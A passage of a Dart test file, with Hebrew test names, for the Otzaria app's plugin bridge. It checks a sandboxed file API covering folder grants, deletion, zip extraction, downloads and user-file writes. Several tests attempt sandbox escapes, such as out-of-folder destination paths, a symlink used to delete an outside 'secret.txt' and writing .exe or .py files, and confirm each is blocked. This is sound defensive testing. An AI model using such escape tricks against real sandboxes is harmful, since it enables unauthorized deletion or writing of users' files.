          isA<Exception>().having(
            (error) => error.toString(),
            'message',
            contains('stream transport unavailable'),
          ),
        ),
      );
      adapter.dispose();
    });
  });

  group('PluginBridgeAdapter fs + pickFolder + download.destPath', () {
    late Directory tempDir;
    late _StubPluginRegistryRepository registry;
    late PluginNetworkAccessResolver originalResolver;

    const downloadHost =
        'https://github.com/YairDaniel11/Otzarya-Unofficial-Books';

    setUp(() async {
      tempDir = await Directory.systemTemp.createTemp('adapter_fs_test_');
      registry = _StubPluginRegistryRepository()..permissionGrant = true;

      // בלי ה-stub הזה הבדיקה מושכת את רשימת ההיתר החיה מ-GitHub, ונצבעת
      // אדום ברגע שמישהו עורך שם כתובת. סנכרון הרשימה האמיתית נבדק ב-
      // plugin_network_allowlist_branch_sync_test.
      originalResolver = PluginNetworkAccessResolver.instance;
      PluginNetworkAccessResolver.instance = PluginNetworkAccessResolver(
        client: MockClient((_) async => http.Response(downloadHost, 200)),
      );
    });

    tearDown(() async {
      PluginNetworkAccessResolver.instance = originalResolver;
      if (await tempDir.exists()) {
        await tempDir.delete(recursive: true);
      }
    });

    const downloadUrl = '$downloadHost/releases/latest/download/books.zip';

    PluginBridgeAdapter buildAdapter({
      required Future<String?> Function({String? title}) pickFolder,
      PluginFileDownloadService? fileDownloadService,
    }) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['ui.feedback', 'network.access'],
          networkEnabled: true,
          networkAllowlist: const [downloadHost],
        ),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          pickFolder: pickFolder,
        ),
        pluginRepository: registry,
        fileDownloadService: fileDownloadService,
        fsService: PluginFsService(),
      );
    }

    String buildZip(String dir, String name) {
      final src = File(p.join(dir, 'hello.txt'))..writeAsStringSync('שלום');
      final zipPath = p.join(dir, name);
      final encoder = ZipFileEncoder()..create(zipPath);
      encoder.addFileSync(src, 'hello.txt');
      encoder.closeSync();
      return zipPath;
    }

    test('ui.pickFolder מחזיר נתיב ומעניק הרשאת כתיבה/מחיקה בתוכו', () async {
      final adapter = buildAdapter(pickFolder: ({title}) async => tempDir.path);

      final res =
          await adapter.execute('ui', 'pickFolder', {'title': 'בחר'}) as Map;
      expect(res['path'], tempDir.path);

      final file = File(p.join(tempDir.path, 'x.zip'))..writeAsBytesSync([1]);
      final del = await adapter.execute('fs', 'deleteFile', {
        'path': file.path,
      });
      expect(del, isTrue);
      expect(file.existsSync(), isFalse);
    });

    test('fs.deleteFolder מוחקת רק צאצא של התיקייה המאושרת', () async {
      final adapter = buildAdapter(pickFolder: ({title}) async => tempDir.path);
      await adapter.execute('ui', 'pickFolder', {});
      final child = Directory(p.join(tempDir.path, 'old'))
        ..createSync(recursive: true);
      File(p.join(child.path, 'data.txt')).writeAsStringSync('למחיקה');

      expect(
        await adapter.execute('fs', 'deleteFolder', {'path': child.path}),
        isTrue,
      );
      expect(child.existsSync(), isFalse);
    });

    test('fs.deleteFolder חוסמת מחיקה של שורש התיקייה המאושרת', () async {
      final granted = Directory(p.join(tempDir.path, 'granted'))
        ..createSync(recursive: true);
      final sentinel = File(p.join(granted.path, 'keep.txt'))
        ..writeAsStringSync('אסור למחוק');
      final adapter = buildAdapter(pickFolder: ({title}) async => granted.path);
      await adapter.execute('ui', 'pickFolder', {});

      await expectLater(
        adapter.execute('fs', 'deleteFolder', {'path': granted.path}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
      expect(sentinel.existsSync(), isTrue);
    });

    test('fs.moveEntry מזיזה צאצאים וחוסמת את שורש התיקייה המאושרת', () async {
      final granted = Directory(p.join(tempDir.path, 'granted'))
        ..createSync(recursive: true);
      final source = File(p.join(granted.path, 'old.txt'))
        ..writeAsStringSync('תוכן');
      final adapter = buildAdapter(pickFolder: ({title}) async => granted.path);
      await adapter.execute('ui', 'pickFolder', {});

      final destination = p.join(granted.path, 'nested', 'new.txt');
      expect(
        await adapter.execute('fs', 'moveEntry', {
          'from': source.path,
          'to': destination,
        }),
        isTrue,
      );
      expect(File(destination).readAsStringSync(), 'תוכן');

      await expectLater(
        adapter.execute('fs', 'moveEntry', {
          'from': granted.path,
          'to': p.join(tempDir.path, 'elsewhere'),
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
      expect(Directory(granted.path).existsSync(), isTrue);
    });

    test('ui.pickFolder דוחה תיקייה מוגנת ואינו מעניק הרשאה', () async {
      final protectedFolder = p.dirname(Platform.resolvedExecutable);
      final adapter = buildAdapter(
        pickFolder: ({title}) async => protectedFolder,
      );

      await expectLater(
        adapter.execute('ui', 'pickFolder', {}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );

      final file = File(p.join(protectedFolder, 'plugin_probe.tmp'));
      await expectLater(
        adapter.execute('fs', 'deleteFile', {'path': file.path}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('forbidden'),
          ),
        ),
      );
    });

    test('ביטול ui.pickFolder מחזיר {path:null} ואינו מעניק הרשאה', () async {
      final adapter = buildAdapter(pickFolder: ({title}) async => null);

      final res = await adapter.execute('ui', 'pickFolder', {}) as Map;
      expect(res['path'], isNull);

      final file = File(p.join(tempDir.path, 'y.zip'))..writeAsBytesSync([1]);
      await expectLater(
        adapter.execute('fs', 'deleteFile', {'path': file.path}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('forbidden'),
          ),
        ),
      );
      // הקובץ לא נמחק — הפעולה נחסמה.
      expect(file.existsSync(), isTrue);
    });

    test('fs.extractZip מחלץ בתוך תיקייה מאושרת', () async {
      final adapter = buildAdapter(pickFolder: ({title}) async => tempDir.path);
      await adapter.execute('ui', 'pickFolder', {});

      final zipPath = buildZip(tempDir.path, 'a.zip');
      final dest = p.join(tempDir.path, 'out');
      final ok = await adapter.execute('fs', 'extractZip', {
        'zipPath': zipPath,
        'destFolder': dest,
      });

      expect(ok, isTrue);
      expect(File(p.join(dest, 'hello.txt')).existsSync(), isTrue);
    });

    test('fs.extractZip חוסם יעד מחוץ לתיקייה מאושרת', () async {
      final granted = Directory(p.join(tempDir.path, 'granted'))..createSync();
      final adapter = buildAdapter(pickFolder: ({title}) async => granted.path);
      await adapter.execute('ui', 'pickFolder', {});

      final zipPath = buildZip(granted.path, 'a.zip');
      await expectLater(
        adapter.execute('fs', 'extractZip', {
          'zipPath': zipPath,
          'destFolder': p.join(tempDir.path, 'evil'),
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('forbidden'),
          ),
        ),
      );
    });

    test('network.download עם destPath שומר בתוך תיקייה מאושרת', () async {
      final client = MockClient(
        (req) async => http.Response.bytes([7, 8, 9], 200),
      );
      final adapter = buildAdapter(
        pickFolder: ({title}) async => tempDir.path,
        fileDownloadService: PluginFileDownloadService(client: client),
      );
      await adapter.execute('ui', 'pickFolder', {});

      final destPath = p.join(tempDir.path, 'books.zip');
      final res = await adapter.execute('network', 'download', {
        'url': downloadUrl,
        'destPath': destPath,
      }) as Map;

      expect(res['path'], destPath);
      expect(File(destPath).readAsBytesSync(), [7, 8, 9]);
    });

    test('network.download מעביר resume לשירות ההורדה', () async {
      final destPath = p.join(tempDir.path, 'resume.zip');
      await File(destPath).writeAsBytes([7, 8]);
      await File('$destPath.resume').writeAsString('$downloadUrl\n"v1"');
      final client = MockClient((request) async {
        expect(request.headers['range'], 'bytes=2-');
        expect(request.headers['if-range'], '"v1"');
        return http.Response.bytes(
          [9],
          206,
          headers: {'content-range': 'bytes 2-2/3', 'etag': '"v1"'},
        );
      });
      final adapter = buildAdapter(
        pickFolder: ({title}) async => tempDir.path,
        fileDownloadService: PluginFileDownloadService(client: client),
      );
      await adapter.execute('ui', 'pickFolder', {});

      await adapter.execute('network', 'download', {
        'url': downloadUrl,
        'destPath': destPath,
        'resume': true,
      });

      expect(File(destPath).readAsBytesSync(), [7, 8, 9]);
    });

    test(
      'network.download עם destPath מחוץ לתיקייה מאושרת נחסם ואינו מוריד',
      () async {
        var hit = false;
        final client = MockClient((req) async {
          hit = true;
          return http.Response.bytes([0], 200);
        });
        final granted = Directory(p.join(tempDir.path, 'granted'))
          ..createSync();
        final adapter = buildAdapter(
          pickFolder: ({title}) async => granted.path,
          fileDownloadService: PluginFileDownloadService(client: client),
        );
        await adapter.execute('ui', 'pickFolder', {});

        await expectLater(
          adapter.execute('network', 'download', {
            'url': downloadUrl,
            'destPath': p.join(tempDir.path, 'evil', 'books.zip'),
          }),
          throwsA(
            isA<Exception>().having(
              (e) => e.toString(),
              'message',
              contains('forbidden'),
            ),
          ),
        );
        expect(hit, isFalse);
      },
    );

    test('fs.deleteFile חסום דרך symlink שמצביע מחוץ לתיקייה מאושרת', () async {
      final granted = Directory(p.join(tempDir.path, 'granted'))..createSync();
      final outside = Directory(p.join(tempDir.path, 'outside'))..createSync();
      final secret = File(p.join(outside.path, 'secret.txt'))
        ..writeAsStringSync('סוד');

      // קישור סימבולי בתוך התיקייה המאושרת שמצביע אל תיקייה חיצונית.
      // ב-Windows ללא Developer Mode/הרשאת admin יצירת symlink נכשלת — דלג.
      final io.Link link;
      try {
        link = io.Link(p.join(granted.path, 'escape'))
          ..createSync(outside.path);
      } catch (_) {
        markTestSkipped('יצירת symlink אינה נתמכת בסביבה זו');
        return;
      }

      final adapter = buildAdapter(pickFolder: ({title}) async => granted.path);
      await adapter.execute('ui', 'pickFolder', {});

      // נתיב שעובר דרך ה-symlink "נראה" בתוך התיקייה המאושרת מבחינת מחרוזת,
      // אבל מצביע בפועל מחוצה לה — ולכן חייב להיחסם.
      await expectLater(
        adapter.execute('fs', 'deleteFile', {
          'path': p.join(link.path, 'secret.txt'),
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('forbidden'),
          ),
        ),
      );
      expect(secret.existsSync(), isTrue); // הקובץ החיצוני לא נמחק
    });
  });

  group('PluginBridgeAdapter fs user files (pick/resolve/read/revoke)', () {
    late Directory tempDir;
    late _StubPluginRegistryRepository registry;
    late PluginFileServer fileServer;
    late HttpClient client;

    setUp(() async {
      tempDir = await Directory.systemTemp.createTemp('adapter_userfile_test_');
      registry = _StubPluginRegistryRepository()..permissionGrant = true;
      fileServer = PluginFileServer();
      client = HttpClient();
    });

    tearDown(() async {
      client.close(force: true);
      await fileServer.close();
      if (await tempDir.exists()) {
        await tempDir.delete(recursive: true);
      }
    });

    PluginBridgeAdapter buildAdapter({
      required Future<String?> Function({
        List<String>? allowedExtensions,
        String? title,
      })
      pickFile,
      Future<String?> Function({
        required String suggestedName,
        List<String>? allowedExtensions,
        String? title,
      })?
      pickSaveLocation,
      List<String> permissions = const [
        'fs.user_files.read',
        'fs.user_files.write',
      ],
    }) {
      return PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: permissions),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: _StubTabsBloc(),
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
          pickFile: pickFile,
          pickSaveLocation: pickSaveLocation,
        ),
        pluginRepository: registry,
        fileServer: fileServer,
      );
    }

    Future<String> fetch(String url) async {
      final request = await client.getUrl(Uri.parse(url));
      final response = await request.close();
      expect(response.statusCode, 200);
      return utf8.decode(await response.expand((chunk) => chunk).toList());
    }

    test(
      'pickUserFile רושם token, מתמיד אותו ב-KV וה-URL מגיש את הקובץ',
      () async {
        final pdf = File(p.join(tempDir.path, 'book.pdf'))
          ..writeAsStringSync('%PDF content');
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => pdf.path,
        );

        final res = await adapter.execute('fs', 'pickUserFile', {}) as Map;

        expect(res['cancelled'], isFalse);
        expect(res['name'], 'book.pdf');
        expect(res['size'], '%PDF content'.length);
        final token = res['token'] as String;
        expect(token, isNotEmpty);
        // ה-grant הותמד ב-KV תחת namespace פנימי.
        expect(registry.kv['_internal/user_file_grants'], contains(token));
        // ה-URL מגיש את תוכן הקובץ בפועל.
        expect(await fetch(res['url'] as String), '%PDF content');
      },
    );

    test(
      'ביטול pickUserFile מחזיר {cancelled:true} בלי להתמיד grant',
      () async {
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => null,
        );

        final res = await adapter.execute('fs', 'pickUserFile', {}) as Map;

        expect(res['cancelled'], isTrue);
        expect(registry.kv['_internal/user_file_grants'], isNull);
      },
    );

    test(
      'resolveFileUrl בונה URL חדש מ-token שהותמד (סימולציית reload)',
      () async {
        final file = File(p.join(tempDir.path, 'notes.txt'))
          ..writeAsStringSync('שלום עולם');
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => file.path,
        );

        final picked = await adapter.execute('fs', 'pickUserFile', {}) as Map;
        final token = picked['token'] as String;

        // reload: רישום הזיכרון של השרת אבד, אך ה-grant נשמר ב-KV.
        await fileServer.close();

        final resolved = await adapter.execute('fs', 'resolveFileUrl', {
          'token': token,
        }) as Map;
        expect(resolved['token'], token);
        expect(resolved['name'], 'notes.txt');
        expect(await fetch(resolved['url'] as String), 'שלום עולם');
      },
    );

    test('resolveFileUrl על token לא מוכר זורק error.not_found', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      await expectLater(
        adapter.execute('fs', 'resolveFileUrl', {'token': 'nope'}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    test('readTextFile מחזיר את תוכן הקובץ המאושר', () async {
      final file = File(p.join(tempDir.path, 'a.txt'))
        ..writeAsStringSync('תוכן טקסטואלי');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {}) as Map;
      final content = await adapter.execute('fs', 'readTextFile', {
        'token': picked['token'],
      });

      expect(content, 'תוכן טקסטואלי');
    });

    test('readTextFile קורא גם קובץ ב-ANSI עברית', () async {
      // הקובץ שהמשתמש בוחר יכול להיות בכל קידוד; `readAsString` היה זורק
      // עליו והתוסף היה מקבל שגיאה במקום את התוכן.
      final file = File(p.join(tempDir.path, 'ansi.txt'))
        ..writeAsBytesSync(const [
          0xFA, 0xE5, 0xEB, 0xEF, 0x20, // "תוכן " ב-Windows-1255
          0xE1, 0xF2, 0xE1, 0xF8, 0xE9, 0xFA, // "בעברית"
        ]);
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {}) as Map;
      final content = await adapter.execute('fs', 'readTextFile', {
        'token': picked['token'],
      });

      expect(content, 'תוכן בעברית');
    });

    test('revokeFile מסיר את ה-grant — resolveFileUrl לאחריו נכשל', () async {
      final file = File(p.join(tempDir.path, 'x.txt'))..writeAsStringSync('x');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {}) as Map;
      final token = picked['token'] as String;

      final revoked = await adapter.execute('fs', 'revokeFile', {
        'token': token,
      });
      expect(revoked, isTrue);
      expect(registry.kv['_internal/user_file_grants'], isNot(contains(token)));

      await expectLater(
        adapter.execute('fs', 'resolveFileUrl', {'token': token}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    // ======================================================================
    // כתיבה: beginBinaryWrite -> PUT -> commitUserFileWrite
    // ======================================================================

    /// שולח את הבייטים ל-uploadUrl, כמו ש-fetch עם body: blob עושה.
    Future<int> upload(String url, String content) async {
      final bytes = utf8.encode(content);
      final request = await client.putUrl(Uri.parse(url));
      request.headers.contentType = ContentType('application', 'octet-stream');
      request.contentLength = bytes.length;
      request.add(bytes);
      final response = await request.close();
      await response.drain();
      return response.statusCode;
    }

    Map<String, dynamic> grants() =>
        jsonDecode(registry.kv['_internal/user_file_grants']!)
            as Map<String, dynamic>;

    test('pickUserFile עם access קריאה-בלבד שומר grant לקריאה', () async {
      final file = File(p.join(tempDir.path, 'a.docx'))..writeAsStringSync('x');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final res = await adapter.execute('fs', 'pickUserFile', {}) as Map;

      expect(res['access'], 'read');
      final grant = grants()[res['token']] as Map;
      expect(grant['access'], 'read');
    });

    test('pickUserFile עם readwrite שומר grant לכתיבה', () async {
      final file = File(p.join(tempDir.path, 'a.docx'))..writeAsStringSync('x');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final res = await adapter.execute('fs', 'pickUserFile', {
        'access': 'readwrite',
      }) as Map;

      expect(res['access'], 'readwrite');
      expect((grants()[res['token']] as Map)['access'], 'readwrite');
    });

    test('readwrite בלי הרשאת כתיבה נדחה', () async {
      registry.permissionGrant = null;
      registry.permissionGrants = {
        'fs.user_files.read': true,
        'fs.user_files.write': false,
      };
      final file = File(p.join(tempDir.path, 'a.docx'))..writeAsStringSync('x');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      await expectLater(
        adapter.execute('fs', 'pickUserFile', {'access': 'readwrite'}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('permission_denied'),
          ),
        ),
      );
    });

    test('access לא חוקי נדחה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      await expectLater(
        adapter.execute('fs', 'pickUserFile', {'access': 'append'}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('invalid_params'),
          ),
        ),
      );
    });

    test('„שמור בשם”: העלאה נכתבת לקובץ חדש ומחזירה token לכתיבה', () async {
      final target = p.join(tempDir.path, 'חידושים.docx');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation:
            ({required suggestedName, allowedExtensions, title}) async {
              expect(suggestedName, 'חידושים.docx');
              expect(allowedExtensions, ['docx']);
              return target;
            },
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {
        'purpose': 'user-file',
        'expectedSize': 5,
      }) as Map;
      expect(ticket['maxBytes'], isA<int>());
      expect(await upload(ticket['uploadUrl'] as String, 'DOCX1'), 204);

      final res = await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
        'suggestedName': 'חידושים',
        'extension': 'docx',
      }) as Map;

      expect(res['cancelled'], isFalse);
      expect(res['name'], 'חידושים.docx');
      expect(res['size'], 5);
      expect(File(target).readAsStringSync(), 'DOCX1');
      // ה-token שחוזר ניתן לכתיבה, וגם משמש לקריאה.
      expect((grants()[res['token']] as Map)['access'], 'readwrite');
      final resolved = await adapter.execute('fs', 'resolveFileUrl', {
        'token': res['token'],
      }) as Map;
      expect(await fetch(resolved['url'] as String), 'DOCX1');
      // ה-session שוחרר וה-temp נמחק. בלי האסרשן הזאת שמירה מוצלחת יכולה
      // להדליף העלאה שנשארת committing לנצח — ואחרי שתיים התוסף חוסם את עצמו.
      expect(fileServer.activeUploadsFor('test.plugin'), 0);
      expect(
        File(
          '${privateWorkDirectory('otzaria_plugin_uploads').path}/'
          '${ticket['writeToken']}.part',
        ).existsSync(),
        isFalse,
      );
      // אין שאריות staging בתיקייה.
      expect(
        Directory(
          tempDir.path,
        ).listSync().where((e) => e.path.endsWith('.otztmp')).toList(),
        isEmpty,
      );
    });

    group('קבצי הרצה אינם יוצאים מהתוסף', () {
      Matcher forbidden() => throwsA(
        isA<Exception>().having(
          (e) => e.toString(),
          'message',
          contains('error.forbidden'),
        ),
      );

      test('סיומת exe נדחית לפני שנפתח דיאלוג השמירה', () async {
        var saveDialogOpened = false;
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => null,
          pickSaveLocation:
              ({required suggestedName, allowedExtensions, title}) async {
                saveDialogOpened = true;
                return p.join(tempDir.path, suggestedName);
              },
        );
        final ticket =
            await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
        await upload(ticket['uploadUrl'] as String, 'MZ');

        await expectLater(
          adapter.execute('fs', 'commitUserFileWrite', {
            'writeToken': ticket['writeToken'],
            'suggestedName': 'OtzariaAIProxy',
            'extension': 'exe',
          }),
          forbidden(),
        );
        expect(saveDialogOpened, isFalse);
        expect(fileServer.activeUploadsFor('test.plugin'), 0);
      });

      test('שם קובץ הרצה שנבחר בדיאלוג אינו נכתב', () async {
        final target = p.join(tempDir.path, 'proxy.py');
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => null,
          pickSaveLocation: ({
            required suggestedName,
            allowedExtensions,
            title,
          }) async => target,
        );
        final ticket =
            await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
        await upload(ticket['uploadUrl'] as String, 'print(1)');

        await expectLater(
          adapter.execute('fs', 'commitUserFileWrite', {
            'writeToken': ticket['writeToken'],
            'suggestedName': 'proxy',
          }),
          forbidden(),
        );
        expect(File(target).existsSync(), isFalse);
      });

      test('קובץ הרצה קיים שנפתח לכתיבה אינו נדרס', () async {
        final file = File(p.join(tempDir.path, 'tool.exe'))
          ..writeAsStringSync('מקורי');
        final adapter = buildAdapter(
          pickFile: ({allowedExtensions, title}) async => file.path,
        );
        final picked = await adapter.execute('fs', 'pickUserFile', {
          'access': 'readwrite',
        }) as Map;
        final ticket =
            await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
        await upload(ticket['uploadUrl'] as String, 'MZ');

        await expectLater(
          adapter.execute('fs', 'commitUserFileWrite', {
            'writeToken': ticket['writeToken'],
            'targetToken': picked['token'],
          }),
          forbidden(),
        );
        expect(file.readAsStringSync(), 'מקורי');
      });
    });

    test('„שמור”: כתיבה חוזרת ל-token דורסת את הקובץ בלי דיאלוג', () async {
      final file = File(p.join(tempDir.path, 'a.docx'))
        ..writeAsStringSync('גרסה ראשונה');
      var saveDialogOpened = false;
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
        pickSaveLocation:
            ({required suggestedName, allowedExtensions, title}) async {
              saveDialogOpened = true;
              return null;
            },
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {
        'access': 'readwrite',
      }) as Map;
      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'גרסה שנייה');

      final res = await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
        'targetToken': picked['token'],
      }) as Map;

      expect(res['cancelled'], isFalse);
      expect(res['token'], picked['token']);
      expect(file.readAsStringSync(), 'גרסה שנייה');
      expect(saveDialogOpened, isFalse);
      expect(fileServer.activeUploadsFor('test.plugin'), 0);
      expect(
        File(
          '${privateWorkDirectory('otzaria_plugin_uploads').path}/'
          '${ticket['writeToken']}.part',
        ).existsSync(),
        isFalse,
      );
    });

    test('token לקריאה בלבד אינו יעד כתיבה, והקובץ אינו נוגע', () async {
      final file = File(p.join(tempDir.path, 'a.docx'))
        ..writeAsStringSync('מקורי');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => file.path,
      );

      final picked = await adapter.execute('fs', 'pickUserFile', {}) as Map;
      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'דריסה');

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
          'targetToken': picked['token'],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('permission_denied'),
          ),
        ),
      );
      expect(file.readAsStringSync(), 'מקורי');
    });

    test('grant בפורמט הישן נקרא כקריאה בלבד', () async {
      final file = File(p.join(tempDir.path, 'legacy.docx'))
        ..writeAsStringSync('מקורי');
      // הפורמט שלפני הכתיבה: token -> path כמחרוזת.
      registry.kv['_internal/user_file_grants'] = jsonEncode({
        'legacytoken': file.path,
      });
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      // קריאה ממשיכה לעבוד.
      final resolved = await adapter.execute('fs', 'resolveFileUrl', {
        'token': 'legacytoken',
      }) as Map;
      expect(await fetch(resolved['url'] as String), 'מקורי');

      // כתיבה אליו נדחית, כי grant ישן אינו יכול להיות readwrite.
      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'דריסה');
      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
          'targetToken': 'legacytoken',
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('permission_denied'),
          ),
        ),
      );
      expect(file.readAsStringSync(), 'מקורי');
    });

    test('ביטול „שמור בשם” אינו כותב קובץ ואינו יוצר grant', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation: ({
          required suggestedName,
          allowedExtensions,
          title,
        }) async => null,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');

      final res = await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
        'suggestedName': 'מסמך',
        'extension': 'docx',
      }) as Map;

      expect(res['cancelled'], isTrue);
      expect(registry.kv['_internal/user_file_grants'], isNull);
      expect(
        Directory(tempDir.path).listSync().map((e) => p.basename(e.path)),
        isNot(contains('מסמך.docx')),
      );
    });

    test('abortBinaryWrite משחרר את ההעלאה ואת המכסה מיד', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');
      final temp = File(
        '${privateWorkDirectory('otzaria_plugin_uploads').path}/'
        '${ticket['writeToken']}.part',
      );
      expect(temp.existsSync(), isTrue);
      expect(fileServer.activeUploadsFor('test.plugin'), 1);

      final aborted = await adapter.execute('fs', 'abortBinaryWrite', {
        'writeToken': ticket['writeToken'],
      });

      expect(aborted, isTrue);
      expect(temp.existsSync(), isFalse);
      expect(fileServer.activeUploadsFor('test.plugin'), 0);
      // ואחריו commit על אותו token נדחה — אין מה לכתוב.
      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    test('abortBinaryWrite בלי writeToken נדחה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      await expectLater(
        adapter.execute('fs', 'abortBinaryWrite', const <String, dynamic>{}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('invalid_params'),
          ),
        ),
      );
    });

    test('commit על writeToken לא מוכר נדחה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': 'nosuchtoken',
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    test('commit שני על אותה העלאה נדחה', () async {
      final target = p.join(tempDir.path, 'once.docx');
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
        pickSaveLocation: ({
          required suggestedName,
          allowedExtensions,
          title,
        }) async => target,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;
      await upload(ticket['uploadUrl'] as String, 'DOCX');
      await adapter.execute('fs', 'commitUserFileWrite', {
        'writeToken': ticket['writeToken'],
      });

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    test('commit לפני שההעלאה הושלמה נדחה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      final ticket = await adapter.execute('fs', 'beginBinaryWrite', {}) as Map;

      await expectLater(
        adapter.execute('fs', 'commitUserFileWrite', {
          'writeToken': ticket['writeToken'],
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('not_found'),
          ),
        ),
      );
    });

    test('purpose שאינו user-file נדחה', () async {
      final adapter = buildAdapter(
        pickFile: ({allowedExtensions, title}) async => null,
      );

      await expectLater(
        adapter.execute('fs', 'beginBinaryWrite', {'purpose': 'plugin-file'}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('unsupported'),
          ),
        ),
      );
    });

    test(
